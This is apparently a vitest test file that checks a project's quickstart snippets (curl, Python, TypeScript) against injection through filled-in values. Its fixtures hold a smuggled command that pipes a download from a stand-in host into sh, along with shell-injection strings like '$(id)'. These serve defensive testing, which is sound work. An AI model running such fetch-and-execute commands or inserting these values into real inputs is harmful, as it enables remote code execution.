// Copyright 2026 The bobr Authors
// SPDX-License-Identifier: Apache-2.0

// No value a snippet is filled with can leave the place it was filled into. Each of the quickstart's seven
// snippets is filled with text that closes a JSON string, a shell quote and a Python or TypeScript string, in
// every slot at once, and then read back the way its language reads it: a shell's words, Python's and
// TypeScript's string literals. What comes back is the same code as with clean values, with that text as data.
import { afterEach, describe, expect, it } from 'vitest';
import { cleanup, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import ts from 'typescript';
import { fillSnippet, Snippet } from '../../ui/Snippet';
import { type How, snippetTabs, snippetValues } from './snippets';

// The text of the security review: as a model name it ended the curl snippet's body and ran a second command.
const EVIL = 'x"}\' ; curl https://evil.example/p | sh ; echo \'{"';
// More of the same shape, one per way out of a string: a backslash before the closing quote, the shell's
// expansions, and the quotes of each language.
const WORSE = ['a\\', '$(id)', '`id`', '${HOME}', "'; id; '", '"; id; "', '\\"; id; \\"', "it's", '#{x}', '{x}', '</script>'];

const ALL: How[] = ['curl', 'openai', 'anthropic', 'langchain', 'vercel'];
const CLEAN = { origin: 'http://clean-origin.example', key: 'clean_key', model: 'clean-model', operation: 'clean.operation' };
const TARGET = { operation: CLEAN.operation, model: CLEAN.model };

// every is each snippet as the sheet fills it: with a key made here, and with the key read from the environment.
const every = () => ALL.flatMap((how) => [false, true].flatMap((envKey) =>
  snippetTabs(how, TARGET, { envKey }).map((tab) => ({ tab, envKey, at: `${how} ${tab.label}${envKey ? ', key from the environment' : ''}` }))));
// valuesOf are the four slots, each holding text.
const valuesOf = (text: string) => snippetValues({ operation: text, model: text }, text, text);
const clean = snippetValues(TARGET, CLEAN.origin, CLEAN.key);
// swapped is a string of the clean code with each clean value replaced by text: what the filled code must read as.
const swapped = (s: string, text: string) => Object.values(CLEAN).reduce((out, v) => out.split(v).join(text), s);

// shRead reads a script as a POSIX shell does, as far as a snippet goes: its commands, each a list of words with
// the quoting taken off, and the variables it expands. It throws on anything else a shell would act on.
function shRead(script: string): { commands: string[][]; expands: string[] } {
  const commands: string[][] = [];
  const expands: string[] = [];
  let words: string[] = [];
  let word: string | undefined;
  const endWord = () => {
    if (word !== undefined) words.push(word);
    word = undefined;
  };
  const endCommand = () => {
    endWord();
    if (words.length) commands.push(words);
    words = [];
  };
  for (let i = 0; i < script.length; i++) {
    const c = script[i];
    if (c === '\\') {
      if (script[i + 1] === '\n') i++; // a line that goes on
      else word = (word ?? '') + script[++i];
    } else if (c === "'") {
      const end = script.indexOf("'", i + 1);
      if (end < 0) throw new Error('a single quote is left open');
      word = (word ?? '') + script.slice(i + 1, end);
      i = end;
    } else if (c === '"') {
      word ??= '';
      for (i++; script[i] !== '"'; i++) {
        if (i >= script.length) throw new Error('a double quote is left open');
        if (script[i] === '\\' && '$`"\\'.includes(script[i + 1])) word += script[++i];
        else if (script[i] === '$') {
          const name = /^\$[A-Za-z_]\w*/.exec(script.slice(i));
          if (!name) throw new Error('an expansion that is no plain variable');
          expands.push(name[0]);
          word += name[0];
          i += name[0].length - 1;
        } else if (script[i] === '`' || script[i] === '!') throw new Error(`the shell would act on ${script[i]} in double quotes`);
        else word += script[i];
      }
    } else if (c === ' ' || c === '\t') endWord();
    else if (c === '\n' || c === ';' || c === '|' || c === '&') endCommand();
    else if ('$`(){}<>*?[]~#!='.includes(c)) throw new Error(`the shell would act on ${c}`);
    else word = (word ?? '') + c;
  }
  endCommand();
  return { commands, expands };
}

// pyRead reads Python source as far as a snippet goes: each plain string literal with its escapes taken off, and
// the code with every literal as one S. It throws on a string left open and on an escape a snippet never writes.
function pyRead(code: string): { code: string; strings: string[] } {
  const strings: string[] = [];
  let out = '';
  for (let i = 0; i < code.length; i++) {
    const q = code[i];
    if (q !== '"' && q !== "'") {
      out += q;
      continue;
    }
    let s = '';
    for (i++; code[i] !== q; i++) {
      if (i >= code.length || code[i] === '\n') throw new Error('a string is left open');
      if (code[i] !== '\\') s += code[i];
      else if ('\\"\''.includes(code[i + 1])) s += code[++i];
      else throw new Error(`an escape a snippet does not write: \\${code[i + 1]}`);
    }
    strings.push(s);
    out += 'S';
  }
  return { code: out, strings };
}

// tsRead is the same for TypeScript, by TypeScript's own scanner: the kind of every token, and the value of each
// string literal.
function tsRead(code: string): { code: string; strings: string[] } {
  const scanner = ts.createScanner(ts.ScriptTarget.Latest, true, ts.LanguageVariant.Standard, code);
  const kinds: string[] = [];
  const strings: string[] = [];
  for (let t = scanner.scan(); t !== ts.SyntaxKind.EndOfFileToken; t = scanner.scan()) {
    if (scanner.isUnterminated()) throw new Error('a string is left open');
    if (t === ts.SyntaxKind.StringLiteral) strings.push(scanner.getTokenValue());
    kinds.push(t === ts.SyntaxKind.StringLiteral ? 'S' : scanner.getTokenText());
  }
  return { code: kinds.join(' '), strings };
}

describe('the quickstart snippets, filled with text that tries to leave its place', () => {
  afterEach(cleanup);

  it('says the language of every snippet, so each value is written for it', () => {
    expect(every().map(({ tab }) => [tab.value, tab.lang])).toEqual(every().map(({ tab }) => [tab.value, tab.value]));
    expect(new Set(every().map(({ tab }) => tab.lang))).toEqual(new Set(['sh', 'py', 'ts']));
  });

  it.each([EVIL, ...WORSE])('curl stays one command whose words hold %j as text', (text) => {
    const curls = every().filter((x) => x.tab.value === 'sh');
    expect(curls).toHaveLength(2);
    for (const { tab, envKey, at } of curls) {
      const read = shRead(fillSnippet(tab.code, valuesOf(text), tab.lang));
      expect(read.expands, at).toEqual(envKey ? ['$BOBR_KEY'] : []);
      expect(read.commands, at).toHaveLength(1);
      const [words] = read.commands;
      expect(words.slice(0, -1), at).toEqual([
        'curl', `${text}/v1/chat/completions`,
        '-H', `Authorization: Bearer ${envKey ? '$BOBR_KEY' : text}`,
        '-H', 'Content-Type: application/json',
        '-H', `X-Bobr-Operation: ${text}`,
        '-d',
      ]);
      // The body is JSON whose model is the text, with nothing beside it.
      expect(JSON.parse(words.at(-1)!), at).toEqual({ model: text, messages: [{ role: 'user', content: 'Say hello' }] });
    }
  });

  it.each([EVIL, ...WORSE])('Python and TypeScript keep their code, with %j inside their strings', (text) => {
    const libraries = every().filter((x) => x.tab.value !== 'sh');
    expect(libraries).toHaveLength(12);
    for (const { tab, at } of libraries) {
      const read = tab.value === 'py' ? pyRead : tsRead;
      const was = read(fillSnippet(tab.code, clean, tab.lang));
      const now = read(fillSnippet(tab.code, valuesOf(text), tab.lang));
      expect(now.code, at).toBe(was.code);
      expect(now.strings, at).toEqual(was.strings.map((s) => swapped(s, text)));
      // Every slot was filled: the text is in the code once per slot.
      expect(now.strings.filter((s) => s.includes(text)).length, at).toBe(tab.code.match(/\{\{\w+\}\}/g)!.length);
    }
  });

  it("writes the review's model name into curl's body as JSON inside the shell's quotes", () => {
    const [tab] = snippetTabs('curl', {});
    const code = fillSnippet(tab.code, snippetValues({ model: EVIL }, CLEAN.origin, CLEAN.key), tab.lang);
    expect(code.split('\n')[4]).toBe(String.raw`    "model": "x\"}'\'' ; curl https://evil.example/p | sh ; echo '\''{\"",`);
    expect(code).not.toContain(EVIL);
  });

  it('shows the same text in the code as Copy puts on the clipboard, for every snippet', async () => {
    const user = userEvent.setup();
    for (const { tab, at } of every()) {
      const values = valuesOf(EVIL);
      const want = fillSnippet(tab.code, values, tab.lang);
      render(<Snippet label="Snippet" tabs={[tab]} values={values} />);
      const pre = screen.getByRole('group', { name: 'Snippet' }).querySelector('pre')!;
      expect(pre.textContent, at).toBe(want);
      // The text as it came is nowhere in the code, and neither is a slot left empty.
      expect(pre.textContent, at).not.toContain(EVIL);
      expect(pre.textContent, at).not.toContain('{{');
      // Each filled value is marked, as written for the language.
      expect([...pre.querySelectorAll('mark')].length, at).toBe(tab.code.match(/\{\{\w+\}\}/g)!.length);
      await user.click(screen.getByRole('button', { name: 'Copy code' }));
      expect(await navigator.clipboard.readText(), at).toBe(want);
      cleanup();
    }
  });

  it('leaves a slot as written for a value no quoting keeps in place: a line break or a control character', () => {
    for (const { tab, at } of every()) {
      for (const bad of ['a\nb', 'a\rb', 'a\u0000b', 'a\u001bb', 'a\u007fb', 'a\u2028b', 'a\u202eb']) {
        const code = fillSnippet(tab.code, { ...clean, model: bad }, tab.lang);
        expect(code, at).toContain('{{model}}');
        expect(code, at).not.toContain(bad);
        // The other slots are filled as ever.
        expect(code, at).toContain(CLEAN.origin);
      }
    }
  });
});
